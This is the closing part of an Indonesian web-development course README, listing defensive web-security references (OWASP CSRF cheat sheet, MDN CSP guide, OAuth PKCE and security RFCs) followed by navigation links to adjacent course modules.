- [OWASP · Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [MDN Web Docs · Content Security Policy (CSP) & Trusted Types](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)
- [IETF RFC 7636 · Proof Key for Code Exchange (PKCE)](https://www.rfc-editor.org/rfc/rfc7636.html)
- [IETF RFC 9700 · Best Current Practice for OAuth 2.0 Security](https://www.rfc-editor.org/rfc/rfc9700.html)

---

← [F14 · Kontrak API web: REST, RFC 9457, OpenAPI & CORS](../F14-kontrak-api-web-rest-rfc-9457-openapi-dan-cors/README.md) · [Fondasi](../README.md) · [Silabus](../../SILABUS.md) · [F16 · Peta arsitektur rendering & performa](../F16-peta-arsitektur-rendering-dan-performa/README.md) →
